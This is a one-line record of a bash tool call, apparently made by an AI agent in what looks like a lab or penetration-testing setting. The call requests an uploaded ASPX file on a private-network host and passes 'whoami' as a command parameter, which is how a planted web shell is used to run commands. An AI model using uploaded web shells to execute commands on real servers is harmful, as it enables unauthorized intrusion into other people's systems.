# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"timeout 15 curl -sS \"http://192.168.56.22/upload/up_probe.aspx?c=whoami\" | sed -e 's/\u003c[^\u003e]*\u003e//g' | grep -v '^[[:space:]]*$' | head -40","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"timeout 15 curl -sS \"http://192.168.56.22/upload/up_probe.aspx?c=whoami\" | sed -e 's/\u003c[^\u003e]*\u003e//g' | grep -v '^[[:space:]]*$' | head -40","timeout":60},"identifier":"read_500_error_body"}
```

